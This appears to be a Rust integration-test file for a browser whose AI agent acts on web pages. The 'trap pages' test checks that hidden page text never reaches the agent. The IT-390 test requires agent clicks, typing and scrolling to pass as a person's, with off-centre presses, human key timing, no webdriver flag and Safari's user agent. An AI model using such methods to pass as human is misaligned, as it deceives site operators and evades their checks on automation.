    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let mut on = String::new();
    for _ in 0..100 {
        on = composer(&mut app);
        if on == "on" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(on, "on", "the kept key, read again");
    // Forgotten: no model, no file.
    ask(
        &mut app,
        "document.querySelector('.compose .account .out').click(); return 'forgot';",
    );
    let mut off = String::new();
    for _ in 0..100 {
        off = composer(&mut app);
        if off == "off" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(off, "off", "forgotten");
    std::thread::sleep(Duration::from_millis(300));
    assert!(
        !app.profile().join("assistant-keys.json").exists(),
        "the file goes with it"
    );
    app.quit();
}

/// IT-368: text that is no control can be found and hovered (Paw couldn't react to a chat message, as the message
/// was no element it could aim at). `view` with `find` gives the page's text with the
/// words a ref; hovering it shows the controls that appear only then; the reaction lands on that message, not on the
/// conversation list that repeats its words.
#[test]
#[ignore]
fn it368_text_is_found_and_hovered() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it368");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(v["result"]["isError"], false, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .to_string()
    };
    let ref_of = |text: &str, what: &str| -> u32 {
        text.lines()
            .find(|l| l.contains(what))
            .and_then(|l| l.trim_start().strip_prefix('['))
            .and_then(|l| l.split(']').next())
            .and_then(|r| r.parse().ok())
            .unwrap_or_else(|| panic!("no {what} in {text}"))
    };
    let opened = tool("open_page", json!({"url": fx.url("/react-chat")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let plain = tool("view", json!({"page": page}));
    assert!(
        !plain.contains("text \"zqxwv kettle\""),
        "a plain view lists controls: {plain}"
    );
    let found = tool("view", json!({"page": page, "find": "zqxwv"}));
    assert!(
        found.contains("link \"Robin · zqxwv kettle\""),
        "the list's link: {found}"
    );
    let message = ref_of(&found, "text \"zqxwv kettle\"");
    // Hovered: its React button shows; clicked; the heart.
    let hovered = tool("hover", json!({"page": page, "ref": message}));
    let react = ref_of(
        &format!(
            "{hovered}\n{}",
            tool("view", json!({"page": page, "find": "React"}))
        ),
        "button \"React\"",
    );
    tool("click", json!({"page": page, "ref": react}));
    // The picker renders on the click's next turns: looked for a moment.
    let mut picker = tool("view", json!({"page": page, "find": "Heart"}));
    let t = Instant::now();
    while !picker.contains("button \"Heart\"") && t.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(150));
        picker = tool("view", json!({"page": page, "find": "Heart"}));
    }
    let heart = ref_of(&picker, "button \"Heart\"");
    tool("click", json!({"page": page, "ref": heart}));
    let read = tool("read", json!({"page": page, "format": "text"}));
    assert!(
        read.contains("Heart on: zqxwv kettle"),
        "on that message: {read}"
    );
    // A row's button 300 px from its text: gone when the first way crossed the gap, it is reached on a second way
    // that stays on the row and crosses the gap in one step; the press lands, trusted.
    let opened = tool("open_page", json!({"url": fx.url("/hover-gap")}));
    let rows = opened.split_whitespace().nth(1).unwrap().to_string();
    tool("hover", json!({"page": rows, "selector": "#text"}));
    tool("click", json!({"page": rows, "selector": "#act"}));
    let out = tool("read", json!({"page": rows, "format": "text"}));
    assert!(
        out.contains("acted:true:0") || out.contains("acted:true:1"),
        "{out}"
    );
    app.quit();
}

/// IT-369: files in Paw's chat. Dropped on the panel (or pasted, or picked with the paperclip): a picture goes
/// to the model as a picture (a large one resized), a text file as its text in a tagged block; the question's bubble
/// shows them as chips; a kind Paw doesn't take is said, not sent. A kept conversation shows them again as chips.
#[test]
#[ignore]
fn it369_assistant_attachments() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Kitchen")]);
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript {
        script: json!({ "tokens_per_second": 4000, "responses": [
            { "blocks": [{ "text": "A picture and a list of three kettles." }] },
        ] }),
    });
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    // A 3000×2000 picture, a CSV and a zip, dropped on the panel.
    let dropped = ask(
        &mut app,
        "const c = document.createElement('canvas'); c.width = 3000; c.height = 2000; const g = c.getContext('2d'); \
         g.fillStyle = '#c33'; g.fillRect(0, 0, 3000, 2000); \
         const png = await new Promise((r) => c.toBlob(r, 'image/png')); \
         const dt = new DataTransfer(); \
         dt.items.add(new File([png], 'kettle.png', { type: 'image/png' })); \
         dt.items.add(new File(['model,price\\nK-1,30\\nK-2,37\\nK-3,41\\n'], 'kettles.csv', { type: 'text/csv' })); \
         dt.items.add(new File([new Uint8Array([80, 75, 3, 4])], 'archive.zip', { type: 'application/zip' })); \
         document.querySelector('#panel').dispatchEvent(new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true })); \
         for (let i = 0; i < 100 && document.querySelectorAll('.tray .chip').length < 2; i++) await new Promise((r) => setTimeout(r, 30)); \
         return JSON.stringify({ chips: [...document.querySelectorAll('.tray .chip .name')].map((n) => n.textContent), \
           notes: [...document.querySelectorAll('.talk .note')].map((n) => n.textContent), \
           send: !document.querySelector('.compose .send').disabled });",
    );
    let dropped: Value = serde_json::from_str(&dropped).unwrap();
    assert_eq!(
        dropped["chips"],
        json!(["kettle.png", "kettles.csv"]),
        "{dropped}"
    );
    assert_eq!(
        dropped["notes"],
        json!(["archive.zip can't be attached: Paw takes pictures and text files."]),
        "{dropped}"
    );
    assert_eq!(dropped["send"], true, "files alone can be sent: {dropped}");
    if let Ok(path) = std::env::var("PW_SHOT") {
        ask(
            &mut app,
            "const input = document.querySelector('.compose textarea'); input.value = 'What are these?'; input.dispatchEvent(new Event('input')); return 'typed';",
        );
        app.call(Command::Screenshot { path });
    }
    ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'What are these?'; input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); return 'asked';",
    );
    let mut done = String::new();
    for _ in 0..200 {
        done = ask(
            &mut app,
            "return document.querySelector('.compose .send').dataset.state === 'send' && document.querySelector('.talk .answer') ? 'done' : '';",
        );
        if done == "done" {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(done, "done");
    let seen: Value = serde_json::from_str(&ask(
        &mut app,
        "const user = window.pwAssistant.transcript() && JSON.parse(window.pwAssistant.transcript()).find((m) => m.role === 'user'); \
         return JSON.stringify({ user, bubble: [...document.querySelectorAll('.talk .asked .chip .name')].map((n) => n.textContent), \
           tray: document.querySelector('.tray').hidden });",
    ))
    .unwrap();
    assert_eq!(
        seen["user"]["images"], 1,
        "the picture went as a picture: {seen}"
    );
    let text = seen["user"]["text"].as_str().unwrap();
    assert!(
        text.starts_with("What are these?")
            && text.contains("<file name=\"kettles.csv\">\nmodel,price\nK-1,30"),
        "the CSV as its text: {text}"
    );
    assert_eq!(
        seen["bubble"],
        json!(["kettle.png", "kettles.csv"]),
        "{seen}"
    );
    assert_eq!(seen["tray"], true, "the tray is empty again");
    // Resized: the picture the model got is at most 2048 px on its longer side.
    let side = ask(
        &mut app,
        "const img = document.querySelector('.talk .asked .chip img'); await img.decode(); return String(Math.max(img.naturalWidth, img.naturalHeight));",
    );
    assert_eq!(side, "2048");
    // A new conversation, then this one again from the list: the files as chips.
    std::thread::sleep(Duration::from_millis(300));
    ask(
        &mut app,
        "document.querySelector('.head [aria-label=\"New Chat\"]').click(); return 'new';",
    );
    std::thread::sleep(Duration::from_millis(300));
    ask(
        &mut app,
        "document.querySelector('.head [aria-label=\"Chats\"]').click(); return 'list';",
    );
    let mut redrawn = String::new();
    for _ in 0..50 {
        let c = ask(
            &mut app,
            "const c = document.querySelector('.chats .chat'); if (c) c.click(); return c ? 'ok' : '';",
        );
        if c == "ok" {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    for _ in 0..50 {
        redrawn = ask(
            &mut app,
            "const b = document.querySelector('.talk .asked'); return b ? b.querySelector('p').textContent + '|' + [...b.querySelectorAll('.chip .name')].map((n) => n.textContent).join(',') : '';",
        );
        if !redrawn.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(
        redrawn, "What are these?|kettles.csv,\u{1F5BC}",
        "kept: the file's name, a picture's mark"
    );
    // The model is given the kept conversation without the picture's empty place (it refuses an empty picture, and
    // the next question with it): a line says a picture was there.
    let said = ask(&mut app, "return window.pwAssistant.transcript();");
    let said: serde_json::Value = serde_json::from_str(&said).unwrap();
    let asked = said
        .as_array()
        .unwrap()
        .iter()
        .find(|m| m["role"] == "user")
        .unwrap_or_else(|| panic!("{said}"));
    assert!(asked["images"].is_null(), "{said}");
    assert!(
        asked["text"]
            .as_str()
            .unwrap_or_default()
            .contains("no longer kept"),
        "{said}"
    );
    app.quit();
}

/// Probe for what the panel's page offers a model that runs on the Mac (WebGPU, its limits, memory).
/// Prints; asserts nothing. `cargo xtask it -- probe_assistant_webgpu --nocapture`.
#[test]
#[ignore]
fn probe_assistant_webgpu() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Probe")]);
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let got = app.call(Command::AssistantCall {
        js: "const out = { gpu: !!navigator.gpu, isSecureContext, crossOriginIsolated, wasmThreads: typeof SharedArrayBuffer !== 'undefined', ua: navigator.userAgent }; \
             if (navigator.gpu) { try { const a = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' }); \
               out.adapter = !!a; if (a) { out.features = [...a.features]; out.maxBuffer = a.limits.maxBufferSize; out.maxStorage = a.limits.maxStorageBufferBindingSize; \
               out.info = a.info ? { vendor: a.info.vendor, arch: a.info.architecture } : null; \
               const d = await a.requestDevice(); out.device = !!d; } } catch (e) { out.error = String(e); } } \
             return JSON.stringify(out);".into(),
    });
    eprintln!("webgpu probe: {}", got.as_str().unwrap_or_default());
    app.quit();
}

/// IT-370: trap pages, what an agent reads of them. Text the page itself hides (not displayed, hidden, in a
/// comment, a template or noscript) never reaches `read` or `view`; page scripts can't reach the browser's own world
/// (its messages, its helpers). Text a person can't see but the page renders (the background's color, offscreen,
/// see-through, zero size, for screen readers only) still reaches some reads: printed as measured, a gap tracks.
#[test]
#[ignore]
fn it370_trap_pages() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it370");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> (String, bool) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        (
            v["result"]["content"][0]["text"]
                .as_str()
                .unwrap_or_default()
                .to_string(),
            v["result"]["isError"] == true,
        )
    };
    let opened = tool("open_page", json!({"url": fx.url("/traps")})).0;
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let hidden = [
        "TRAPDISPLAYNONE",
        "TRAPVISHIDDEN",
        "TRAPCOMMENT",
        "TRAPTEMPLATE",
        "TRAPNOSCRIPT",
    ];
    let unseen = [
        "TRAPWHITE",
        "TRAPNEARWHITE",
        "TRAPOFFSCREEN",
        "TRAPOPACITY",
        "TRAPFONTZERO",
        "TRAPHEIGHTZERO",
        "TRAPSRONLY",
    ];
    let mut gaps = Vec::new();
    let seen = ["TRAPVISIBLEPLAIN", "TRAPVISIBLEARIA", "TRAPVISIBLESYSTEM"];
    let mut leaks = Vec::new();
    for (what, text) in [
        (
            "read markdown",
            tool("read", json!({"page": page, "max_bytes": 0})).0,
        ),
        (
            "read text",
            tool(
                "read",
                json!({"page": page, "format": "text", "max_bytes": 0}),
            )
            .0,
        ),
        (
            "view",
            tool("view", json!({"page": page, "budget_bytes": 0})).0,
        ),
        (
            "view find",
            tool("view", json!({"page": page, "find": "cancel"})).0,
        ),
    ] {
        for u in unseen {
            if text.contains(u) {
                gaps.push(format!("{what}: {u}"));
            }
        }
        for h in hidden {
            if text.contains(h) {
                leaks.push(format!("{what}: {h}"));
            }
        }
        if what == "read text" {
            for v in seen {
                assert!(text.contains(v), "{what} keeps what people see: {v}");
            }
        }
    }
    eprintln!("it370: still reaching an agent: {gaps:?}");
    assert!(leaks.is_empty(), "hidden text reached the agent: {leaks:?}");
    // The page's scripts don't reach the browser's world.
    let text = tool(
        "read",
        json!({"page": page, "format": "text", "find": "Reach"}),
    )
    .0;
    assert!(
        text.contains(r#"Reach {"webkit":false,"pw":false,"early":false}"#),
        "{text}"
    );
    app.quit();
}

/// IT-390: what a page sees of an agent is what it sees of a person. The page of `/seen` records its window, its
/// focus and every event of a hover, a click, typing, a list picked by key, the wheel over the page and over a list
/// inside it, and a drag with the pointer, in each place an agent acts (its own tab on the stage, one the user
/// watches, a tab of the user's own it was let into); none of it may be what only a program produces:
/// - the window has a frame, the page lies inside it, and events' screen points lie inside it too;
/// - the page has the keyboard from its first script on, in a tab the user isn't looking at;
/// - the pointer travels (moves before the first press, `:hover` applies), a press holds its button for a
///   moment and reports it down (somewhere in its target, not the exact middle each time), a key rests down for a
///   moment, the wheel turns in steps, and a target outside the viewport comes into it by the wheel, not by a jump;
/// - every event is the engine's own (`isTrusted`), with a time of its own;
/// - the user agent carries the installed Safari's version, and the interfaces Safari shows are there.
///
/// Times are the events' own (`t - lag`): when a page is slow to get to an event says nothing of who made it.
#[test]
#[ignore]
fn it390_a_page_sees_a_person() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    // In a tab nobody looks at, on its stage.
    let p = a.ok("page.open", json!({"url": fx.url("/seen")}))["page"].clone();
    seen_as_a_person(&mut a, "parked", &p, true);
    // In one the user watches (its tab selected in their window): the same page, the same person.
    let p = a.ok("page.open", json!({"url": fx.url("/seen")}))["page"].clone();
    let tab: u64 = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    app.call(Command::SelectTab { tab });
    assert_eq!(app.state()["windows"][0]["watch"]["locked"], true);
    seen_as_a_person(&mut a, "watched", &p, true);
    // And in a tab of the user's own that the agent was let into, while the user is in another.
    app.call(Command::OpenTab {
        url: Some(fx.url("/seen")),
        owner: None,
        background: Some(false),
    });
    app.wait(None, "finished", 0);
    let profile = app.profile().to_path_buf();
    let asking = {
        let path = profile.clone();
        std::thread::spawn(move || {
            let mut helper = Agent::connect(&path);
            helper.ok(
                "hello",
                json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "helper"}),
            );
            helper
                .call(
                    "page.access_request",
                    json!({"minutes": 5, "timeout_ms": 30_000}),
                )
                .map_err(|_| helper.last_error.clone())
        })
    };
    app.until("request bar", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|bar| bar.starts_with("helper asks to work in this tab"))
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Allow
    let p = asking.join().unwrap().expect("allowed")["page"].clone();
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Elsewhere")),
        owner: None,
        background: Some(false),
    });
    app.wait(None, "finished", 0);
    let mut helper = Agent::connect(&profile);
    helper.ok(
        "hello",
        json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "helper"}),
    );
    seen_as_a_person(&mut helper, "the user's own tab", &p, false);
    app.quit();
}

/// IT-391: an agent's own pace. Two agents in one browser: one asks for `instant` when it says hello, the other
/// says nothing and gets the browser's (`quick`). Each types into a page of its own, and the page's record of the
/// keys says which is which. A name that is no pace is refused; an agent's pace goes with its last connection.
#[test]
#[ignore]
fn it391_an_agents_own_pace() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    // From one key going down to the next, as the page saw it (the events' own time): the median.
    let key_gap = |a: &mut Agent| -> f64 {
        let p = a.ok("page.open", json!({"url": fx.url("/seen")}))["page"].clone();
        a.ok(
            "act.type",
            json!({"page": p, "target": {"selector": "#t"}, "text": "hi there, hand"}),
        );
        a.ok(
            "act.click",
            json!({"page": p, "target": {"selector": "#r"}}),
        );
        let text = a.ok("tree.read", json!({"page": p}))["text"]
            .as_str()
            .unwrap()
            .to_string();
        let seen: Value = serde_json::from_str(
            text.lines()
                .find_map(|l| l.trim().strip_prefix("SEEN "))
                .unwrap_or_else(|| panic!("no report in {text}")),
        )
        .unwrap();
        assert_eq!(seen["state"]["text"], "hi there, hand");
        let downs: Vec<f64> = seen["log"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["type"] == "keydown" && e["code"] != "ShiftLeft")
            .map(|e| e["t"].as_f64().unwrap() - e["lag"].as_f64().unwrap())
            .collect();
        let mut gaps: Vec<f64> = downs.windows(2).map(|w| w[1] - w[0]).collect();
        gaps.sort_by(|a, b| a.total_cmp(b));
        a.ok("page.close", json!({"page": p}));
        gaps[gaps.len() / 2]
    };
    let hello = |a: &mut Agent, more: Value| {
        let mut p = json!({"protocol": pw_protocol::PROTOCOL_VERSION});
        for (k, v) in more.as_object().unwrap() {
            p[k] = v.clone();
        }
        a.call("hello", p)
    };
    let mut plain = Agent::connect(app.profile());
    hello(&mut plain, json!({})).unwrap();
    let mut fast = Agent::connect(app.profile());
    hello(&mut fast, json!({"token": "fast", "pace": "instant"})).unwrap();
    let quick = key_gap(&mut plain);
    let instant = key_gap(&mut fast);
    assert!(
        quick >= 45.0,
        "the browser's pace is a hand's: keys {quick} ms apart"
    );
    assert!(
        instant < 35.0,
        "the agent asked for no waiting: keys {instant} ms apart"
    );
    // One agent's choice is its own: the other still types as before.
    let quick = key_gap(&mut plain);
    assert!(
        quick >= 45.0,
        "another agent's pace changed this one's: {quick} ms"
    );

    // A name that is no pace.
    let mut odd = Agent::connect(app.profile());
    assert_eq!(
        hello(&mut odd, json!({"pace": "fastest"})),
        Err("invalid_request".into())
    );

    // The pace goes with the agent's last connection: the same agent, back without one, types at the browser's.
    drop(fast);
    std::thread::sleep(Duration::from_millis(400));
    let mut back = Agent::connect(app.profile());
    hello(&mut back, json!({"token": "fast"})).unwrap();
    let again = key_gap(&mut back);
    assert!(
        again >= 45.0,
        "a pace outlived its agent's connection: {again} ms"
    );
    app.quit();
}

/// IT-390's checks on its page `p`, in `mode`. `opened_by_agent`: the agent opened the page itself (one the user
/// opened had the keyboard or not as the user left it).
fn seen_as_a_person(a: &mut Agent, mode: &str, p: &Value, opened_by_agent: bool) {
    use serde_json::json;
    eprintln!("IT-390: {mode}");
    let act = |a: &mut Agent, method: &str, mut params: Value| -> Value {
        params["page"] = p.clone();
        let r = a.ok(method, params);
        assert_eq!(r["trusted"], true, "{method}: {r}");
        r
    };
    act(a, "act.hover", json!({"target": {"selector": "#h"}}));
    act(a, "act.click", json!({"target": {"selector": "#b"}}));
    act(
        a,
        "act.type",
        json!({"target": {"selector": "#t"}, "text": "hi there"}),
    );
    act(
        a,
        "act.select",
        json!({"target": {"selector": "#s"}, "label": "Green"}),
    );
    act(
        a,
        "act.scroll",
        json!({"target": {"selector": "#list"}, "dy": 300}),
    );
    act(a, "act.scroll", json!({"dy": 400}));
    act(a, "act.scroll", json!({"dy": -400}));
    act(
        a,
        "act.drag",
        json!({"target": {"selector": "#knob"}, "to": {"selector": "#track"}}),
    );
    // A button far below the viewport, then one far above it: the wheel brings each into view.
    act(a, "act.click", json!({"target": {"selector": "#far"}}));
    act(a, "act.click", json!({"target": {"selector": "#r"}}));
    let text = a.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    let seen: Value = serde_json::from_str(
        text.lines()
            .find_map(|l| l.trim().strip_prefix("SEEN "))
            .unwrap_or_else(|| panic!("no report in {text}")),
    )
    .unwrap();
    let num = |v: &Value| v.as_f64().unwrap_or_else(|| panic!("a number: {v}"));
    let at = |e: &Value| num(&e["t"]) - num(&e["lag"]);
    let log = seen["log"].as_array().unwrap();
    let of = |ty: &str| -> Vec<&Value> { log.iter().filter(|e| e["type"] == ty).collect() };

    // The window, and the events inside it.
    let w = &seen["window"];
    assert!(
        num(&w["outerWidth"]) >= num(&w["innerWidth"]) && num(&w["innerWidth"]) > 0.0,
        "{w}"
    );
    assert!(
        num(&w["outerHeight"]) > num(&w["innerHeight"]),
        "a window has more than its page: {w}"
    );
    for e in of("mousedown") {
        assert!(
            num(&e["sx"]) >= num(&w["screenX"])
                && num(&e["sx"]) <= num(&w["screenX"]) + num(&w["outerWidth"])
                && num(&e["sy"]) >= num(&w["screenY"])
                && num(&e["sy"]) <= num(&w["screenY"]) + num(&w["outerHeight"]),
            "a press outside its own window: {e} in {w}"
        );
    }

    // The keyboard: a page opened as an address typed in has none at its first script and has it once loaded, as in
    // Safari, through every event, in a tab nobody looks at.
    if opened_by_agent {
        assert_eq!(seen["early"]["hasFocus"], false, "none at the first script");
    }
    assert!(
        log.iter().all(|e| e["hasFocus"] == true),
        "through every event"
    );

    // The pointer.
    let first_press = log
        .iter()
        .position(|e| e["type"] == "mousedown")
        .expect("a press");
    let moves_before = log[..first_press]
        .iter()
        .filter(|e| e["type"] == "mousemove")
        .count();
    assert!(
        moves_before >= 3,
        "the pointer travels to its first press: {moves_before} moves"
    );
    assert!(
        log.iter().any(|e| e["hover"] == true),
        "`:hover` applies under it"
    );
    assert!(
        of("mousedown").iter().all(|e| e["buttons"] == 1),
        "a press reports its button down"
    );
    assert!(of("mouseup").iter().all(|e| e["buttons"] == 0));
    let (downs, ups) = (of("mousedown"), of("mouseup"));
    for (d, u) in downs.iter().zip(&ups) {
        let held = at(u) - at(d);
        assert!(held >= 15.0, "a press holds for a moment: {held} ms");
    }

    // Presses land in their targets, not on the exact middle of each (an empty field's neither; one that holds text
    // keeps the middle across).
    let on_buttons: Vec<&Value> = downs
        .iter()
        .filter(|e| ["b", "far", "r", "t"].contains(&e["on"].as_str().unwrap_or("")))
        .copied()
        .collect();
    assert!(on_buttons.len() >= 4, "{on_buttons:?}");
    let dead_centre = |e: &&Value| num(&e["off"][0]).abs() < 0.75 && num(&e["off"][1]).abs() < 0.75;
    assert!(
        !on_buttons.iter().all(dead_centre),
        "every press on the exact middle of its button: {on_buttons:?}"
    );

    // And not the instant the pointer arrives: it rests there a moment first.
    for (i, e) in log.iter().enumerate() {
        if e["type"] != "mousedown" || !["b", "far", "r"].contains(&e["on"].as_str().unwrap_or(""))
        {
            continue;
        }
        if let Some(arrived) = log[..i].iter().rev().find(|m| m["type"] == "mousemove") {
            let rest = at(e) - at(arrived);
            assert!(rest >= 12.0, "pressed {rest} ms after arriving: {e}");
        }
    }

    // Keys.
    let (kd, ku) = (of("keydown"), of("keyup"));
    assert!(
        kd.len() >= 8 && kd.len() == ku.len(),
        "{} down, {} up",
        kd.len(),
        ku.len()
    );
    for (d, u) in kd.iter().zip(&ku) {
        let rest = at(u) - at(d);
        assert!(rest >= 12.0, "a key rests down for a moment: {rest} ms");
    }
    for pair in kd.windows(2) {
        let gap = at(pair[1]) - at(pair[0]);
        assert!(
            gap >= 25.0,
            "keys follow each other no faster than a hand: {gap} ms"
        );
    }

    // The wheel, over the page and over the list.
    assert!(
        of("wheel").len() >= 6,
        "the wheel turns in steps: {}",
        of("wheel").len()
    );
    assert!(
        num(&seen["state"]["listTop"]) >= 290.0,
        "the list scrolled: {}",
        seen["state"]
    );
    assert!(
        num(&seen["state"]["maxTop"]) >= 390.0,
        "the page scrolled: {}",
        seen["state"]
    );

    // A target outside the viewport is scrolled to as under a hand: by the wheel, in steps, never in one jump.
    assert_eq!(
        seen["state"]["reached"], "reached true",
        "the far button was pressed"
    );
    assert!(
        num(&seen["state"]["maxTop"]) >= 1000.0,
        "the page scrolled to it: {}",
        seen["state"]
    );
    let step = num(&seen["state"]["maxStep"]);
    assert!(step <= 400.0, "the page jumped {step} px at once");

    // What the actions did.
    assert_eq!(seen["state"]["text"], "hi there");
    assert_eq!(seen["state"]["colour"], "Green");
    let knob = num(&seen["state"]["knob"]);
    assert!(
        (knob - 140.0).abs() <= 2.0,
        "the knob followed the pointer to the track's middle: {knob}"
    );

    // Every event the engine's own, at a time of its own.
    let untrusted: Vec<&Value> = log.iter().filter(|e| e["trusted"] != true).collect();
    assert!(untrusted.is_empty(), "from script: {untrusted:?}");
    for e in log {
        let lag = num(&e["lag"]);
        assert!(
            (-50.0..2000.0).contains(&lag),
            "an event from another time: {e}"
        );
    }

    // Safari's version and interfaces.
    assert_eq!(seen["webdriver"], false);
    let safari = std::process::Command::new("/usr/libexec/PlistBuddy")
        .args([
            "-c",
            "Print :CFBundleShortVersionString",
            "/Applications/Safari.app/Contents/Info.plist",
        ])
        .output()
        .ok()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .filter(|v| !v.is_empty());
    if let Some(version) = safari {
        let ua = seen["ua"].as_str().unwrap();
        assert!(
            ua.contains(&format!("Version/{version} Safari/")),
            "{ua} against Safari {version}"
        );
    }
    for (name, kind) in seen["has"].as_object().unwrap() {
        assert_eq!(kind, "function", "{name} is there, as in Safari");
    }
    // What the system would refuse this app when used isn't offered to pages.
    for (name, kind) in seen["lacks"].as_object().unwrap() {
        assert_eq!(
            kind, "undefined",
            "{name} isn't offered without its entitlement"
        );
    }
    // Safari's object for messaging extensions, from WebKit itself where this macOS has the means.
    let browser = seen["browser"].as_str().unwrap();
    assert!(
        browser == "[object WebPageNamespace]" || browser == "[object Undefined]",
        "window.browser is WebKit's own or absent: {browser}"
    );
}

/// IT-371: a scroll says what came of it (Paw scrolled a feed faster than it loaded and took a part for the
/// whole). New items, still loading, at the end, didn't move.
#[test]
#[ignore]
fn it371_scroll_says_what_came() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it371");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(v["result"]["isError"], false, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .to_string()
    };
    let opened = tool("open_page", json!({"url": fx.url("/feed")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let mut said = Vec::new();
    for _ in 0..4 {
        let s = tool("scroll", json!({"page": page, "dy": 20000}));
        let text = tool(
            "read",
            json!({"page": page, "format": "text", "max_bytes": 0}),
        );
        said.push(format!("{s} [posts: {}]", text.matches("Post ").count()));
    }
    eprintln!("it371: {said:#?}");
    assert!(
        said[0].contains("new items came") || said[0].contains("still loading"),
        "{said:?}"
    );
    assert!(
        said.iter().filter(|s| s.contains("new items came")).count() >= 2,
        "{said:?}"
    );
    assert!(said[3].contains("at the end of the page"), "{said:?}");
    let up = tool("scroll", json!({"page": page, "dy": -100000}));
    let top = tool("scroll", json!({"page": page, "dy": -100}));
    assert!(top.contains("didn't move: at the top"), "{up} / {top}");

    // A feed that shows no busy mark while it loads: a scroll to the bottom waits for the request it started, so
    // each of a loop of scrolls brings the next ten (a script's loop otherwise ran ahead of the page).
    let opened = tool("open_page", json!({"url": fx.url("/feed-quiet")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let quiet: Vec<String> = (0..4)
        .map(|_| tool("scroll", json!({"page": page, "dy": 20000})))
        .collect();
